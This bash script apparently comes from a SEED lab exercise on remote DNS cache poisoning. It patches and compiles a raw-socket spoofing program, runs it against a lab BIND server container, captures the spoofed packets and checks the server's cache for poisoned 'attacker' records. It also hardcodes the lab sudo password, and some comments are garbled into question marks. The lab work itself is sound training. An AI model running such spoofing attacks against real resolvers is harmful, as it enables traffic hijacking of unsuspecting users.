#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
cd /home/seed/lab13/remote/volumes || exit 1

# ?????? socket
python3 - <<'PY'
import re
s = open('attack.c').read()
s = s.replace('static int g_sock = -1;', '/* one socket per packet (SEED original style) */')
s = s.replace('    init_socket();\n', '')
s = s.replace('''void init_socket(void)
{
    int enable = 1;
    g_sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (g_sock < 0) { perror("socket"); exit(1); }
    if (setsockopt(g_sock, IPPROTO_IP, IP_HDRINCL, &enable, sizeof(enable)) < 0) {
        perror("setsockopt"); exit(1);
    }
}''', '')
s = s.replace('''void send_raw_packet(char *buffer, int pkt_size)
{
    struct sockaddr_in dest_info;
    memset(&dest_info, 0, sizeof(dest_info));

    struct ipheader *ip = (struct ipheader *)buffer;
    dest_info.sin_family = AF_INET;
    dest_info.sin_addr   = ip->iph_destip;

    sendto(g_sock, buffer, pkt_size, 0,
           (struct sockaddr *)&dest_info, sizeof(dest_info));
}''', '''void send_raw_packet(char *buffer, int pkt_size)
{
    struct sockaddr_in dest_info;
    int enable = 1;
    memset(&dest_info, 0, sizeof(dest_info));

    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) return;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &enable, sizeof(enable));

    struct ipheader *ip = (struct ipheader *)buffer;
    dest_info.sin_family = AF_INET;
    dest_info.sin_addr   = ip->iph_destip;

    sendto(sock, buffer, pkt_size, 0, (struct sockaddr *)&dest_info, sizeof(dest_info));
    close(sock);
}''')
open('attack.c','w').write(s)
print('patched')
PY
grep -n "socket(" attack.c | head -5
gcc -O2 -o attack attack.c || exit 1
echo "build ok"

c local-dns-server-10.9.0.53 pkill tcpdump 2>/dev/null
printf 'dees\n' | $D docker exec -d local-dns-server-10.9.0.53 tcpdump -i eth0 -n -s0 -w /tmp/c2.pcap 'udp and dst port 33333'
sleep 1
printf 'dees\n' | $D docker exec -d -w /volumes seed-attacker timeout 40 ./attack
sleep 5
c local-dns-server-10.9.0.53 pkill -INT tcpdump
sleep 1
echo "--- ???+????"
c local-dns-server-10.9.0.53 tcpdump -r /tmp/c2.pcap -nn 2>&1 | awk '{print $3}' | sort | uniq -c | sort -rn | head -8

echo "=== ?????"
sleep 36
c local-dns-server-10.9.0.53 rndc dumpdb -cache
echo "--- attacker ??"
c local-dns-server-10.9.0.53 grep -c attacker /var/cache/bind/dump.db
c local-dns-server-10.9.0.53 grep -n attacker /var/cache/bind/dump.db | head -3
c seed-attacker pkill -f attack 2>/dev/null
echo "=== DONE"